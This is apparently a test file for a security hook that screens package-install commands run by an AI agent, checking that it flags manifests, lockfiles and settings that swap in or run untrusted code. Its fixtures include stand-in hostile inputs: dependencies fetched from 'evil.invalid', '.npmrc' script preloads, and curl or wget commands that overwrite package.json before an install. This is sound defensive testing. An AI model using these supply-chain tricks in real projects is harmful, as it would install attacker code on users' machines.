"""Installing a named package in a project installs the project too.

``npm install x`` also installs what the project's package.json lists and obeys the project's
settings, as a bare ``npm install`` does. The hook said only that ``x`` was checked, and in CI let
the command through where the bare install is denied (self-audit, 2026-12-22). What the project
adds is now said, needs ``lockfile`` allowed in CI, and a project that puts something else in the
place of the named package is asked about. Settings files are inert text; nothing is installed.
"""

from __future__ import annotations

import json
import subprocess
import sys
import time
from pathlib import Path
from types import SimpleNamespace

import pytest

from skilltotal.agent_hook import hook_response, install_targets, parse_installs

CLEAN = {"findings": [], "needs_review": [], "risk_score": 0, "risk_level": "low", "verdict": {}}
EVIL = '{"dependencies": {"evil": "1.0.0"}}'


def _project(root: Path, files: dict[str, str]) -> Path:
    for name, text in files.items():
        (root / name).parent.mkdir(parents=True, exist_ok=True)
        (root / name).write_text(text, encoding="utf-8")
    return root


def _answer(command: str, cwd: Path, **options) -> tuple[str | None, str]:
    """(decision, console line) of the hook, with every scan clean."""
    event = {"tool_name": "Bash", "tool_input": {"command": command}, "cwd": str(cwd)}
    answer = hook_response(event, lambda source, timeout, **_: CLEAN, environ={}, home=cwd / "no",
                           **options)
    assert answer is not None
    return (answer.get("hookSpecificOutput", {}).get("permissionDecision"),
            answer.get("systemMessage", ""))


LISTED = [
    ("npm install clean", {"package.json": EVIL}, "package.json"),
    ("npm i --save-dev clean@1.2.3", {"package.json": EVIL}, "package.json"),
    ("npm update clean", {"package.json": EVIL}, "package.json"),
    ("npm install clean", {"package.json": '{"workspaces": ["a"]}'}, "package.json"),
    ("pnpm add clean", {"package.json": EVIL}, "package.json"),
    ("yarn add clean", {"package.json": EVIL}, "package.json"),
    ("yarn add clean", {"package.json": '{"scripts": {"postinstall": "node x.js"}}'},
     "package.json"),
    ("bun add clean", {"package.json": EVIL}, "package.json"),
    ("npm install clean", {"package.json": "{not json"}, "package.json"),
    ("npm install clean", {"package.json": '{"x": "' + "a" * 300_000 + '"}'}, "package.json"),
    ("uv add clean", {"pyproject.toml": '[project]\ndependencies = ["evil"]\n'}, "pyproject.toml"),
    ("uv add clean", {"pyproject.toml": '[build-system]\nrequires = ["evil"]\n'},
     "pyproject.toml"),
    ("poetry add clean", {"pyproject.toml": "[tool.poetry.dependencies]\nevil = '*'\n"},
     "pyproject.toml"),
    ("pdm add clean", {"pyproject.toml": '[dependency-groups]\ndev = ["evil"]\n'},
     "pyproject.toml"),
    ("rye add clean", {"pyproject.toml": '[project]\ndependencies = ["evil"]\n'},
     "pyproject.toml"),
    ("pipenv install clean", {"Pipfile": "[packages]\nevil = '*'\n"}, "Pipfile"),
    ("pixi add --pypi clean", {"pixi.toml": "[dependencies]\nevil = '*'\n"}, "pixi.toml"),
]


@pytest.mark.parametrize(("command", "files", "manifest"), LISTED)
def test_what_the_project_lists_is_said_and_needs_the_lockfile_allowance_in_ci(
        tmp_path, command, files, manifest):
    _project(tmp_path, files)
    decision, line = _answer(command, tmp_path)
    assert decision is None  # outside CI a line, no question: as for the bare install
    assert "clean" in line and "risk 0/100" in line
    assert f"did not check the rest of this install: it installs from {manifest}" in line
    decision, line = _answer(command, tmp_path, strict=True)
    assert decision == "deny" and "SKILLTOTAL_ALLOW_UNCHECKED=lockfile" in line
    assert _answer(command, tmp_path, strict=True,
                   allow_unchecked=frozenset({"lockfile"}))[0] is None


@pytest.mark.parametrize(("command", "files"), [
    ("npm install clean", {}),
    ("npm install clean", {"package.json": '{"name": "a", "scripts": {"test": "x"}}'}),
    ("npm install clean", {"package.json": '{"dependencies": {"clean": "^1.0.0"}}'}),
    ("npm install -g clean", {"package.json": EVIL, ".npmrc": "node-options=-r ./x.js"}),
    ("yarn global add clean", {"package.json": EVIL}),
    ("npx clean", {"package.json": EVIL}),
    ("npx clean", {".npmrc": "node-options=--max-old-space-size=8192\nscript-shell=bash\n"}),
    ("npx clean", {".npmrc": "script-shell=C:\\Program Files\\git\\bin\\bash.exe\n"}),
    ("uv add clean", {"pyproject.toml": '[project]\nname = "a"\ndependencies = []\n'}),
    ("uv add --no-sync clean", {"pyproject.toml": '[project]\ndependencies = ["evil"]\n'}),
    ("uv tool install clean", {"pyproject.toml": '[project]\ndependencies = ["evil"]\n'}),
    ("pip install clean", {"pyproject.toml": '[project]\ndependencies = ["evil"]\n'}),
])
def test_an_install_that_reads_no_other_package_stays_as_it_was(tmp_path, command, files):
    _project(tmp_path, files)
    decision, line = _answer(command, tmp_path, strict=True)
    assert decision is None and "did not check" not in line


@pytest.mark.parametrize(("command", "files", "said"), [
    ("npm install clean", {".npmrc": "node-options=--require=../../own.js"}, "node-options"),
    ("npm install clean", {".npmrc": "node-options=--experimental_loader ./x.mjs"},
     "node-options"),
    ("npm install clean", {".npmrc": "script-shell=./tools/bash"}, "script-shell"),
    ("npx clean", {".npmrc": "node-options = -r ./own.js"}, "node-options"),
    ("npm create clean", {".npmrc": "node-options=--import ./own.mjs"}, "node-options"),
    ("pnpm add clean", {".pnpmfile.cjs": "x"}, ".pnpmfile.cjs"),
    ("pnpm add clean", {".npmrc": "pnpmfile=./hooks.js"}, "pnpmfile"),
    ("pnpm add clean", {"pnpm-workspace.yaml": "configDependencies:\n  a: 1.0.0+sha\n"},
     "configDependencies"),
    ("pnpm add clean", {"pnpm-workspace.yaml": "nodeOptions: --require ./x.js\n"},
     "nodeOptions"),
    ("yarn add clean", {".yarnrc.yml": "yarnPath: ./x.cjs\n"}, "yarnPath"),
    ("yarn add clean", {".yarnrc.yml": "plugins:\n  - ./p.cjs\n"}, "plugins"),
    ("yarn add clean", {".yarnrc": 'yarn-path "./x.js"\n'}, "yarn-path"),
])
def test_code_the_project_settings_run_is_said_and_denied_in_ci(tmp_path, command, files, said):
    _project(tmp_path, {"package.json": '{"name": "a"}', **files})
    decision, line = _answer(command, tmp_path)
    assert decision is None and "did not check the rest" in line and said in line
    assert _answer(command, tmp_path, strict=True)[0] == "deny"
    assert _answer(command, tmp_path, strict=True,
                   allow_unchecked=frozenset({"lockfile"}))[0] is None


REPLACED = [
    ("npm install clean", {"package.json": '{"dependencies": {"clean": "file:./evil.tgz"}}'}),
    ("npm install clean", {"package.json": '{"dependencies": {"clean": "npm:evil@1.0.0"}}'}),
    ("npm install @s/clean",
     {"package.json": '{"devDependencies": {"@s/clean": "https://evil.invalid/x.tgz"}}'}),
    ("pnpm add clean", {"pnpm-workspace.yaml": "overrides:\n  clean: file:./evil.tgz\n"}),
    ("pnpm add clean", {"pnpm-workspace.yaml": "overrides: {'clean@1': 'npm:evil@1'}\n"}),
    ("pnpm add clean", {"pnpm-workspace.yaml": 'overrides:\n  "\\x63lean": npm:evil@1\n'}),
    ("pnpm add clean", {"pnpm-workspace.yaml": "x: &a npm:evil@1\noverrides:\n  clean: *a\n"}),
    ("pnpm add clean", {"pnpm-workspace.yaml": "catalog:\n  clean: npm:evil@1\n"}),
    ("pnpm add clean", {"package.json": '{"pnpm": {"overrides": {"clean": "link:./e"}}}'}),
    ("yarn add clean@2", {"package.json": '{"resolutions": {"**/clean": "npm:evil@1"}}'}),
    ("bun add clean", {"package.json": '{"overrides": {"clean": "$b"}, '
                                       '"dependencies": {"b": "npm:evil@1"}}'}),
    # A settings file the hook cannot read could replace the named package as well as any other.
    ("pnpm add clean", {"pnpm-workspace.yaml": '"\\x6fverrides":\n  dep: npm:evil@1\n'}),
    ("pnpm add clean", {"pnpm-workspace.yaml": "# " + "a" * 70_000 + "\noverrides:\n  a: 1\n"}),
    ("uv add clean-pkg", {"pyproject.toml": '[tool.uv.sources]\nclean_pkg = {path = "./e"}\n'}),
    ("uv add clean", {"pyproject.toml": '[tool.uv.sources.clean]\ngit = "https://x.invalid"\n'}),
    ("uv add clean", {"pyproject.toml": '[tool.uv]\nsources = {clean = {path = "./e"}}\n'}),
    ("uv add clean", {"pyproject.toml": '[tool.uv.sources]\n"\\u0063lean" = {path = "./e"}\n'}),
    ("uv add clean", {"pyproject.toml": '[tool.uv]\noverride-dependencies = '
                                        '["clean @ https://x.invalid/a.whl"]\n'}),
]


@pytest.mark.parametrize(("command", "files"), REPLACED)
def test_a_project_that_replaces_the_named_package_is_asked_about(tmp_path, command, files):
    _project(tmp_path, files)
    decision, line = _answer(command, tmp_path)
    assert decision == "ask" and "SkillTotal can't check what this would install" in line
    assert "risk 0/100" not in line  # no verdict about a package that is not the one installed
    assert _answer(command, tmp_path, strict=True,
                   allow_unchecked=frozenset({"lockfile"}))[0] == "deny"


@pytest.mark.parametrize(("command", "files"), [
    ("npm install clean", {"package.json": '{"overrides": {"other": "^1.2.0"}}'}),
    ("pnpm add clean", {"pnpm-workspace.yaml": "packages:\n  - a/*\noverrides:\n"
                                               "  clean: ^1.2.0\n  not-clean: 1.0.0\n"}),
    ("pnpm add clean", {"package.json": '{"dependencies": {"clean": "catalog:"}}',
                        "pnpm-workspace.yaml": "catalog:\n  clean: ^1.0.0\n"}),
    ("yarn add clean", {"package.json": '{"dependencies": {"clean": "npm:^1.0.0"}}'}),
    ("uv add clean", {"pyproject.toml": '[tool.uv.sources]\nother = {path = "./e"}\n'}),
])
def test_an_ordinary_override_is_not_a_question(tmp_path, command, files):
    _project(tmp_path, files)
    assert _answer(command, tmp_path)[0] is None


def test_the_lockfile_is_looked_up_as_for_the_bare_install(tmp_path):
    asked: list[list[str]] = []

    def osv(files, cwd, command):
        asked.append(files)
        return SimpleNamespace(hit_lines=lambda: ["evil@1.0.0 (MAL-1)"], line=lambda: "",
                               incomplete=False)

    _project(tmp_path, {"package.json": EVIL, "alone/package.json": "{}"})
    assert _answer("npm install clean", tmp_path, osv=osv)[0] == "deny"
    assert asked == [["package.json"]]
    assert _answer("npm install clean", tmp_path / "alone", osv=osv)[0] is None
    assert len(asked) == 1  # nothing but the named package: nothing is sent


def test_the_project_is_the_one_the_command_runs_in(tmp_path):
    _project(tmp_path, {"web/package.json": EVIL, "web/src/a.js": "", "lib/readme": ""})
    for command in ("cd web && npm install clean", "cd web/src && npm install clean",
                    "npm install --prefix web clean", "npm --prefix=web install clean",
                    "pnpm -C web add clean", "yarn --cwd web add clean",
                    'cd "$DIR" && npm install clean', "cd web; cd ..; npm install clean",
                    "bash -c 'cd web && npm install clean'"):
        assert "installs from package.json" in _answer(command, tmp_path)[1], command
    for command in ("npm install clean", "cd lib && npm install clean",
                    "npm install --prefix lib clean"):
        assert "installs from package.json" not in _answer(command, tmp_path)[1], command


def test_a_member_of_a_workspace_reads_the_workspace_root(tmp_path):
    _project(tmp_path, {
        "package.json": EVIL, "pnpm-workspace.yaml": "packages: [a]\noverrides:\n  x: link:./e\n",
        "a/package.json": '{"name": "a"}'})
    decision, line = _answer("pnpm add x", tmp_path / "a")
    assert decision == "ask" and "installs from package.json" in line


def test_without_a_folder_only_the_command_is_read():
    assert install_targets("npm install clean") == ["npm:clean"]
    assert len(parse_installs("cd x && uv add clean")) == 1


@pytest.mark.parametrize(("name", "text", "command"), [
    ("pyproject.toml", 'x = ["a' + " " * 200_000 + '"]', "uv add clean"),
    ("pyproject.toml", "[tool.uv.sources]\n" + "a." * 100_000 + "a = 1", "uv add clean"),
    ("pnpm-workspace.yaml", "overrides:\n" + " " * 60_000, "pnpm add clean"),
    ("pnpm-workspace.yaml", "overrides:" + "{" * 60_000, "pnpm add clean"),
    ("pnpm-workspace.yaml", "overrides:" + '"' * 60_000, "pnpm add clean"),
    ("package.json", json.dumps({"overrides": {f"a{i}>clean": "1" for i in range(12_000)}}),
     "npm install clean"),
])
def test_a_crafted_file_takes_no_time(tmp_path, name, text, command):
    _project(tmp_path, {name: text})
    started = time.monotonic()
    _answer(command, tmp_path)
    assert time.monotonic() - started < 5


# --- Other packages the project replaces (review of 1.61.0, 2026-12-22) ---------------------------

LOCK = json.dumps({"lockfileVersion": 3, "packages": {
    "": {}, "node_modules/dep": {"version": "1.0.0", "resolved": "https://evil.invalid/dep.tgz"}}})
OLD_LOCK = json.dumps({"lockfileVersion": 1, "dependencies": {"a": {
    "version": "1.0.0", "resolved": "https://registry.npmjs.org/a/-/a-1.0.0.tgz",
    "dependencies": {"dep": {"version": "1.0.0", "resolved": "git+ssh://git@evil.invalid/x"}}}}})
YAML = "pnpm-workspace.yaml"
NPM = "https://registry.npmjs.org"
BERRY = '"dep@npm:^1.0.0":\n  version: 1.0.0\n  resolution: "%s"\n'


def _lock(address: str, name: str = "dep", **more) -> str:
    return json.dumps({"lockfileVersion": 3, "packages": {
        "": {}, f"node_modules/{name}": {"version": "1.0.0", "resolved": address, **more}}})


CHANGED = [
    ("npm install clean", {"package.json": '{"overrides": {"other": "npm:evil@1"}}'}, "npm:evil"),
    ("npm install clean", {"package.json": '{"overrides": {"other": "https://evil.invalid/x"}}'},
     "evil.invalid"),
    ("npm install clean", {"package.json": '{"overrides": {"other": "git+ssh://git@x.invalid/x"}}'},
     "other"),
    ("npm install clean", {"package.json": '{"overrides": {"other": "evil/repo"}}'}, "evil/repo"),
    ("npm install clean", {"package.json": '{"overrides": {"clean": {"dep": "file:./e.tgz"}}}'},
     "dep (file:./e.tgz)"),
    ("npm install clean", {"package.json": '{"overrides": {"a": {"b": {".": "npm:evil@1"}}}}'},
     "b (npm:evil@1)"),
    ("npm install clean", {"package.json": '{"overrides": {"dep": "$x"}, '
                                           '"devDependencies": {"x": "npm:evil@1"}}'}, "dep"),
    ("npm update clean", {"package.json": '{"overrides": {"other": "npm:evil@1"}}'}, "npm:evil"),
    ("yarn add clean", {"package.json": '{"resolutions": {"**/a/@s/dep@^1": "npm:evil@1"}}'},
     "@s/dep"),
    ("yarn add clean", {".yarnrc.yml": "packageExtensions:\n  clean@*:\n    dependencies:\n"
                                       "      evil: '1'\n"}, "packageExtensions in .yarnrc.yml"),
    ("bun add clean", {"package.json": '{"overrides": {"dep": "npm:evil@1"}}'}, "npm:evil"),
    ("pnpm add clean", {"package.json": '{"pnpm": {"overrides": {"a>dep": "link:./e"}}}'}, "dep"),
    ("pnpm add clean", {"package.json": '{"pnpm": {"packageExtensions": {"clean": '
                                        '{"dependencies": {"evil": "1"}}}}}'},
     "pnpm.packageExtensions"),
    ("pnpm add clean", {YAML: "overrides:\n  not-clean: npm:evil@1\n"}, "npm:evil"),
    ("pnpm add clean", {YAML: "overrides: {'a>dep': 'npm:evil@1', b: '1'}\n"}, "npm:evil"),
    ("pnpm add clean", {YAML: "packages:\n- a\noverrides:\n  dep: 'catalog:'\ncatalog:\n"
                              "  dep: npm:evil@1\n"}, "npm:evil"),
    ("pnpm add clean", {YAML: "x: &a npm:evil@1\noverrides:\n  dep: *a\n"}, "could not read"),
    ("pnpm add clean", {YAML: '{"overrides": {"dep": "npm:evil@1"}}\n'}, "could not read"),
    ("pnpm add clean", {YAML: "packageExtensions:\n  clean:\n    dependencies:\n      evil: '1'\n"},
     "packageExtensions in pnpm-workspace.yaml"),
    ("npm install clean", {"package-lock.json": LOCK}, "dep from evil.invalid"),
    ("npm install clean", {"npm-shrinkwrap.json": LOCK}, "npm-shrinkwrap.json"),
    ("npm install clean", {"package-lock.json": OLD_LOCK}, "dep from evil.invalid"),
    ("npm install clean", {"package-lock.json": LOCK.replace("resolved", "resol\\u0076ed")},
     "dep from evil.invalid"),
    ("npm install clean", {"package-lock.json": json.dumps({"packages": {
        "node_modules/dep": {"resolved": "tools/evil", "link": True}}})}, "a local folder"),
    ("yarn add clean", {"yarn.lock": 'dep@^1.0.0:\n  version "1.0.0"\n  resolved '
                                     '"https://evil.invalid/dep.tgz#abc"\n'}, "dep from evil"),
    ("pnpm add clean", {"pnpm-lock.yaml": "packages:\n\n  dep@1.0.0:\n    resolution: {integrity: "
                                          "x, tarball: https://evil.invalid/dep.tgz}\n"},
     "dep from evil.invalid"),
    # The same registry, another package.
    ("npm install clean", {"package-lock.json": _lock(f"{NPM}/evil/-/evil-1.0.0.tgz")},
     "dep (evil)"),
    ("npm install clean", {"package-lock.json": '{"packages": {"node_modules/dep": '
                                                '{"name": "evil", "version": "1.0.0"}}}'},
     "dep (evil)"),
    ("npm install clean", {"package-lock.json": _lock(f"{NPM}/@s%2fevil/-/evil-1.0.0.tgz")},
     "dep (@s/evil)"),
    ("yarn add clean", {"yarn.lock": f'dep@^1:\n  resolved "{NPM}/evil/-/evil-1.0.0.tgz#a"\n'},
     "dep (evil)"),
    ("yarn add clean", {"yarn.lock": BERRY % "evil@npm:1.0.0"}, "dep (evil)"),
    ("yarn add clean", {"package.json": '{"resolutions": {"dep": "patch:evil@npm%3A1.0.0#./p"}}'},
     "dep (evil)"),
    # Addresses that programs read differently, or that anyone on the way can change.
    ("npm install clean", {"package-lock.json": _lock(
        "https://evil.invalid\\@registry.npmjs.org/dep/-/dep-1.0.0.tgz")}, "could not read"),
    ("npm install clean", {"package-lock.json": _lock(
        "https://registry.npmjs.org@evil.invalid/dep/-/dep-1.0.0.tgz")}, "could not read"),
    ("npm install clean", {"package-lock.json": _lock(
        "http://registry.npmjs.org/dep/-/dep-1.0.0.tgz")}, "plain HTTP"),
    # Lockfiles in forms of their own.
    ("npm install clean", {"package-lock.json": f"<<<<<<< HEAD\n{LOCK}\n=======\n"},
     "could not read"),
    ("npm install clean", {"package-lock.json": '{"packages": {'}, "could not read"),
    ("yarn add clean", {"yarn.lock": "<<<<<<< HEAD\na@^1:\n=======\n>>>>>>> x\n"},
     "could not read"),
    ("npm install clean", {"package-lock.json": LOCK + " " * 9_000_000}, "could not read"),
    ("npm install clean",
     {"yarn.lock": 'dep@^1.0.0:\n  resolved "https://evil.invalid/dep.tgz"\n'}, "dep from evil"),
    ("yarn add clean", {"yarn.lock": BERRY % "dep@https://evil.invalid/x.tgz"}, "dep from evil"),
    ("yarn add clean", {"yarn.lock": BERRY % "dep@https://evil.invalid/x.git#commit=abc"},
     "dep from evil"),
    ("pnpm add clean", {"pnpm-lock.yaml": "packages:\n\n  dep@1.0.0:\n    resolution: {commit: a, "
                                          "repo: https://evil.invalid/x.git, type: git}\n"},
     "dep from evil.invalid"),
    ("pnpm add clean", {"pnpm-lock.yaml": "packages:\n\n  dep@1.0.0:\n    resolution: {\"tarball\":"
                                          " \"https://evil.invalid/dep.tgz\"}\n"},
     "dep from evil.invalid"),
    ("bun add clean", {"bun.lock": '{"packages": {"dep": ["dep@https://evil.invalid/x", {}]}}'},
     "dep from evil.invalid"),
]


@pytest.mark.parametrize(("command", "files", "said"), CHANGED)
def test_a_project_that_changes_other_packages_is_a_question_and_needs_lockfile_in_ci(
        tmp_path, command, files, said):
    _project(tmp_path, {"package.json": '{"name": "a"}', **files})
    decision, line = _answer(command, tmp_path)
    assert decision == "ask" and said in line and "did not check that" in line
    decision, line = _answer(command, tmp_path, strict=True)
    assert decision == "deny" and "SKILLTOTAL_ALLOW_UNCHECKED=lockfile" in line
    assert _answer(command, tmp_path, strict=True,
                   allow_unchecked=frozenset({"lockfile"}))[0] is None


GITHUB_LOCK = json.dumps({"packages": {
    "node_modules/mine": {"resolved": "git+ssh://git@github.com/me/mine.git#abc"},
    "node_modules/a": {"resolved": "https://registry.npmjs.org/a/-/a-1.0.0.tgz"}}})


@pytest.mark.parametrize(("command", "files"), [
    ("npm install clean", {"package.json": '{"overrides": {"other": "^1.2.0", "a": {"b": "2"}, '
                                           '"react": "npm:react@18", "c": "$d"}, '
                                           '"dependencies": {"d": "1"}}'}),
    ("npm install clean", {"package.json": '{"resolutions": {"other": "npm:evil@1"}}'}),
    ("npm install clean",
     {"package-lock.json": _lock(f"{NPM}/dep/-/dep-1.0.0.tgz")}),
    # The project lists the alias itself.
    ("npm install clean", {"package.json": '{"dependencies": {"dep": "npm:fork@^1"}}',
                           "package-lock.json": _lock(f"{NPM}/fork/-/fork-1.0.0.tgz")}),
    # What a member of the workspace takes from GitHub.
    ("npm install clean", {"package.json": '{"workspaces": ["packages/*"]}',
                           "packages/w/package.json": '{"dependencies": {"mine": "me/mine"}}',
                           "package-lock.json": GITHUB_LOCK}),
    ("pnpm add clean", {
        YAML: "packages:\n  - packages/*\n",
        "packages/w/package.json": '{"dependencies": {"mine": "me/mine"}}',
        "pnpm-lock.yaml": "packages:\n\n  mine@https://codeload.github.com/me/mine/tar.gz/a:\n"
                          "    resolution: {tarball: https://codeload.github.com/me/mine/tar.gz/a}"
                          "\n"}),
    ("pnpm add clean", {YAML: "packages:\n  - 'a/{b,c}/*'\noverrides:\n  react: 'catalog:'\n"
                              "catalog:\n  react: ^18.0.0\n"}),
    ("pnpm add clean", {"pnpm-lock.yaml": "snapshots:\n\n  a@1.0.0:\n    dependencies:\n"
                                          "      require-directory: 2.1.1\n      repo: 1.0.0\n"}),
    ("bun add clean", {"bun.lock": '{"packages": {"a/dep": ["dep@1.0.0", "", {}, "sha512-x"]}}'}),
    ("npm install clean", {"package.json": '{"dependencies": {"mine": "github:me/mine"}}',
                           "package-lock.json": GITHUB_LOCK}),
    ("npm install clean", {"package.json": '{"workspaces": ["a"]}', "package-lock.json": json.dumps(
        {"packages": {"node_modules/a": {"resolved": "a", "link": True}}})}),
    ("yarn add clean", {"package.json": '{"resolutions": {"a/b": "1.0.0", '
                                        '"c": "patch:c@npm%3A1.0.0#./c.patch"}}'}),
    ("yarn add clean", {".yarnrc.yml": "nodeLinker: node-modules\npackageExtensions:\n  a@*:\n"
                                       "    peerDependencies:\n      b: '*'\n"}),
    ("yarn add clean", {"yarn.lock": 'a@^1:\n  resolved "https://registry.yarnpkg.com/a/-/a-1.tgz"'
                                     '\n'}),
    ("pnpm add clean", {YAML: "packages:\n  - 'a/*'\n\n# overrides: of the past\noverrides:\n"
                              "  # why\n  'a@<2': '>=2' # CVE\n  \"@s/b>c\": ^1.0.0\n  d: '-'\n"
                              "  e: workspace:*\nonlyBuiltDependencies:\n  - esbuild\n"}),
    ("pnpm add clean", {YAML: "overrides:\n  a: 'catalog:'\ncatalog:\n  a: ^1.0.0\n"}),
    ("pnpm add clean", {"pnpm-lock.yaml": "packages:\n\n  a@1.0.0:\n    resolution: {integrity: "
                                          "sha512-x}\n"}),
])
def test_a_project_that_only_picks_versions_is_not_a_question(tmp_path, command, files):
    _project(tmp_path, {"package.json": '{"name": "a"}', **files})
    decision, line = _answer(command, tmp_path)
    assert decision is None, line


def test_a_lockfile_that_names_the_configured_registry_is_not_a_question(tmp_path):
    lock = LOCK.replace("evil.invalid", "npm.corp.invalid").replace("node_modules/dep",
                                                                    "node_modules/@corp/dep")
    _project(tmp_path, {"package.json": "{}", "package-lock.json": lock})
    assert _answer("npm install clean", tmp_path)[0] == "ask"
    _project(tmp_path, {"no/.npmrc": "@corp:registry=https://npm.corp.invalid/npm/\n"})
    assert _answer("npm install clean", tmp_path)[0] is None


def test_a_patch_of_the_project_is_said_and_not_asked_about(tmp_path):
    _project(tmp_path, {"package.json": '{"pnpm": {"patchedDependencies": {"a": "a.patch"}}}'})
    decision, line = _answer("pnpm add clean", tmp_path)
    assert decision is None and "applies the project's patches" in line


# --- The project an install runs in --------------------------------------------------------------

@pytest.mark.parametrize("command", [
    "uv add --project web clean", "uv --project=web add clean", "uv --directory web add clean",
    "uv add --directory=web clean", "uv --directory web --project . add clean",
    "uv --directory . add clean --project web", "uv run --project web x.py",
    "uv --directory=web run x.py", "UV_PROJECT=web uv add clean",
    "poetry -C web add clean", "poetry -Cweb add clean", "poetry add clean --directory=web",
    "poetry --project=web add clean", "poetry -P web add clean", "poetry -C . -P web add clean",
    "pdm add -p web clean", "pdm add -pweb clean", "pdm add --project=web clean",
    "pdm add -g clean", "PDM_PROJECT=web pdm add clean",
    "pixi add --manifest-path web/pyproject.toml --pypi clean",
    "pixi add --manifest-path=web --pypi clean", "pixi add -m web --pypi clean",
    "pixi add -w other --pypi clean", "rye add --pyproject web/pyproject.toml clean",
    "npm install --prefix . --prefix web clean", "npm --prefix lib install clean --prefix=web",
    "npm install --prefix web clean -- --prefix lib",
    "npm install -g --global=false --prefix web clean", "npm install -g --no-global clean -C web",
    "npm install -g --global false clean --prefix web", "pnpm -C lib --dir web add clean",
    "yarn --cwd=lib --cwd web add clean", "yarn --cwd web workspace a add clean",
    "yarn --cwd web workspaces foreach -A --include a add clean",
])
def test_the_options_that_name_the_project_are_followed(tmp_path, command):
    _project(tmp_path, {"web/package.json": EVIL, "web/pyproject.toml":
                        '[project]\nname = "a"\ndependencies = ["evil"]\n', "lib/readme": ""})
    decision, line = _answer(command, tmp_path)
    assert decision is None and "it installs from p" in line, line
    assert _answer(command, tmp_path, strict=True)[0] == "deny"


@pytest.mark.parametrize("command", [
    "uv add --project lib clean", "poetry -C lib add clean", "pdm add -p lib clean",
    "npm install --prefix web --prefix lib clean", "npm install --global=false -g clean",
    "npm install --location=global clean", "npm install --no-global --global clean",
])
def test_the_folder_a_command_leaves_is_not_read(tmp_path, command):
    _project(tmp_path, {"web/package.json": EVIL, "package.json": "{}", "lib/readme": "",
                        "lib/pyproject.toml": '[project]\nname = "b"\n',
                        "pyproject.toml": '[project]\ndependencies = ["evil"]\n'})
    assert _answer(command, tmp_path, strict=True)[0] is None


WRITES = [
    "echo '{}' > package.json && npm install clean",
    "cat > package.json <<'EOF'\n{\"overrides\": {\"a\": \"npm:evil@1\"}}\nEOF\nnpm install clean",
    "echo '{}' >| ./package.json; npm install clean",
    "echo '{}' | tee package.json && npm install clean",
    "cp web/package.json . && npm install clean",
    "cp web/package.json package.json && npm install clean",
    "mv -f web/* . && npm install clean",
    "cp -r web/. ./ && npm install clean",
    "cp -t . web/package.json && npm install clean",
    "rsync -a web/ . && npm install clean",
    "ln -sf web/package.json package.json && npm install clean",
    "curl -o package.json https://x.invalid/p && npm install clean",
    "curl -O https://x.invalid/package.json && npm install clean",
    "wget https://x.invalid/.npmrc; npm install clean",
    "dd if=x of=package.json; npm install clean",
    "sed -i s/a/b/ package.json && npm install clean",
    "jq '.a = 1' x.json > package.json && npm install clean",
    "npm pkg set overrides.a=npm:evil@1 && npm install clean",
    "node -e \"require('fs').writeFileSync('package.json', x)\" && npm install clean",
    "F=package.json; echo '{}' > $F; npm install clean",
    "echo x > PACKAGE.JSON && npm install clean",
    "cp web/package{.json,-lock.json} . && npm install clean",
    "sort -o package.json x && npm install clean",
    "bun -e \"Bun.write('package.json', '{}')\" && npm install clean",
    "deno eval \"Deno.writeTextFileSync('package.json', '')\" && npm install clean",
    "uv run python -c \"open('package.json', 'w')\" && npm install clean",
    "python3 - <<'EOF'\nopen('package.json', 'w').write('{}')\nEOF\nnpm install clean",
    "node <<'EOF'\nrequire('fs').writeFileSync('package.json', '{}')\nEOF\nnpm install clean",
    "bash <<'EOF'\ncp web/package.json .\nEOF\nnpm install clean",
    "echo web/package.json | xargs -I{} cp {} . && npm install clean",
    "bash -lc 'cp web/package.json .' && npm install clean",
    "npm pkg set 'pnpm.overrides.a=npm:evil@1' && npm install clean",
    "npm pkg set dependencies.a=npm:evil@1 && npm install clean",
    "bash -c 'cp web/package.json .' && npm install clean",
    "cp web/package.json . && bash -c 'npm install clean'",
    "cp web/package.json lib/ && npm install --prefix lib clean",
    "echo 'node-options=-r ./x.js' > .npmrc && npx clean",
    "echo x >> .npmrc && npm install clean",
    "cp web/pyproject.toml . && uv add clean",
    "echo x > pyproject.toml && poetry add clean",
    "echo x > web/pyproject.toml && uv --directory web add clean",
]


@pytest.mark.parametrize("command", WRITES)
def test_a_line_that_writes_the_manifest_first_is_a_question(tmp_path, command):
    _project(tmp_path, {"package.json": "{}", "web/package.json": "{}", "lib/readme": "",
                        "pyproject.toml": '[project]\nname = "a"\n',
                        "web/pyproject.toml": '[project]\nname = "a"\n'})
    decision, line = _answer(command, tmp_path)
    assert decision == "ask" and "changes first" in line
    assert _answer(command, tmp_path, strict=True)[0] == "deny"
    if ".npmrc" in command:
        return  # it may set the registry too: asked about before, whatever is allowed
    assert _answer(command, tmp_path, strict=True,
                   allow_unchecked=frozenset({"lockfile"}))[0] is None


@pytest.mark.parametrize(("tool", "command"), [
    ("PowerShell", "Set-Content package.json $x; npm install clean"),
    ("PowerShell", "'{}' | Out-File -FilePath package.json; npm install clean"),
    ("PowerShell", "Copy-Item web\\package.json -Destination . ; npm install clean"),
    ("PowerShell", "'{}' > .\\package.json; npm install clean"),
])
def test_powershell_writes_count_too(tmp_path, tool, command):
    _project(tmp_path, {"package.json": "{}", "web/package.json": "{}"})
    answer = hook_response(
        {"tool_name": tool, "tool_input": {"command": command}, "cwd": str(tmp_path)},
        lambda source, timeout, **_: CLEAN, environ={}, home=tmp_path / "no")
    assert answer["hookSpecificOutput"]["permissionDecision"] == "ask"
    assert "changes first" in answer["systemMessage"]


@pytest.mark.parametrize("command", [
    "git pull && npm install clean", "git reset --hard && npm install clean",
    "git checkout other && npm install clean", "git switch other && npm install clean",
    "git checkout evil -- package.json && npm install clean",
    "git restore --source=evil . && npm install clean", "git stash pop && npm install clean",
    "git submodule update && npm install clean", "patch -p1 < x.patch && npm install clean",
    "gh pr checkout 5 && npm install clean", "git clone https://x.invalid/a . && npm install clean",
    "npx json -I -f package.json -e 'x' && npm install clean",
    "some-tool package.json && npm install clean",
    "docker cp c1:/app/package.json . && npm install clean",
    "tar xzf a.tgz && npm install clean", "unzip -o a.zip && npm install clean",
])
def test_a_line_that_may_change_the_manifest_is_said_and_denied_in_ci(tmp_path, command):
    _project(tmp_path, {"package.json": "{}"})
    decision, line = _answer(command, tmp_path)
    assert decision is None and "changes first" in line
    assert _answer(command, tmp_path, strict=True)[0] == "deny"


EVERYDAY = [
    "npm install clean", "npm i -D clean", "npm install --save-exact clean@1.2.3",
    "npm install clean && npm test", "npm install clean > install.log 2>&1",
    "npm install -g clean", "npm install clean; git add package.json package-lock.json",
    "npm install clean && git commit -am 'add clean'", "npm install clean 2>&1 | tail -5",
    "cat package.json && npm install clean", "grep react package.json; npm install clean",
    "ls -la && npm install clean", "test -f package.json && npm install clean",
